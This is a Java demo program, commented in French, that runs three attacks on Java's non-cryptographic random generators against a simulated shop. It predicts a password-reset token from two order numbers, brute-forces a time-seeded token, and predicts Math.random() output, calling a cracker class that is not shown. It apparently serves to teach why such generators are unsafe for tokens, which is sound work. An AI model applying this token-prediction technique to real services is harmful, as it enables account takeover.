import java.util.List;

// Démo des trois attaques contre java.util.Random et Math.random().
public class AttackDemo {

    public static void main(String[] args) {
        // ---------- Attaque 1 : état interne retrouvé à partir de valeurs publiques ----------
        System.out.println("=== Attaque 1 : prédire un jeton à partir de 2 numéros de commande ===");
        VulnerableTokenService shop = new VulnerableTokenService();
        int order1 = shop.nextOrderNumber();   // l'attaquant passe une commande
        int order2 = shop.nextOrderNumber();   // puis une deuxième
        System.out.println("Numéros de commande vus par l'attaquant : " + order1 + ", " + order2);

        long start = System.nanoTime();
        RandomCracker cracker = RandomCracker.fromTwoInts(order1, order2);
        long ms = (System.nanoTime() - start) / 1_000_000;
        String predicted = VulnerableTokenService.toToken(cracker.nextInt(), cracker.nextInt());

        String real = shop.newResetToken();    // jeton envoyé par e-mail à la victime
        System.out.println("Jeton prédit par l'attaquant : " + predicted + "  (calculé en " + ms + " ms)");
        System.out.println("Jeton réel envoyé à la victime : " + real);
        System.out.println("Identiques ? " + predicted.equals(real));

        // ---------- Attaque 2 : graine tirée de l'heure ----------
        System.out.println();
        System.out.println("=== Attaque 2 : graine = System.currentTimeMillis() ===");
        long requestTime = System.currentTimeMillis();
        String victimToken = VulnerableTokenService.tokenForSeed(requestTime);
        // L'attaquant sait à 5 secondes près quand il a demandé la réinitialisation.
        long guess = requestTime + 3_200;
        List<String> candidates = RandomCracker.candidatesAroundTime(guess, 5_000);
        System.out.println("Jetons candidats à essayer : " + candidates.size());
        System.out.println("Le vrai jeton est dans la liste ? " + candidates.contains(victimToken)
                + " (position " + candidates.indexOf(victimToken) + ")");

        // ---------- Attaque 3 : Math.random() ----------
        System.out.println();
        System.out.println("=== Attaque 3 : prédire Math.random() à partir de deux valeurs ===");
        double seen1 = Math.random();
        double seen2 = Math.random();
        start = System.nanoTime();
        RandomCracker mathCracker = RandomCracker.fromTwoDoubles(seen1, seen2);
        ms = (System.nanoTime() - start) / 1_000_000;
        double predictedDouble = mathCracker.nextDouble();
        double actualDouble = Math.random();
        System.out.println("Valeurs vues     : " + seen1 + ", " + seen2);
        System.out.println("Valeur prédite   : " + predictedDouble + "  (calculé en " + ms + " ms)");
        System.out.println("Math.random()    : " + actualDouble);
        System.out.println("Identiques ? " + (predictedDouble == actualDouble));
    }
}
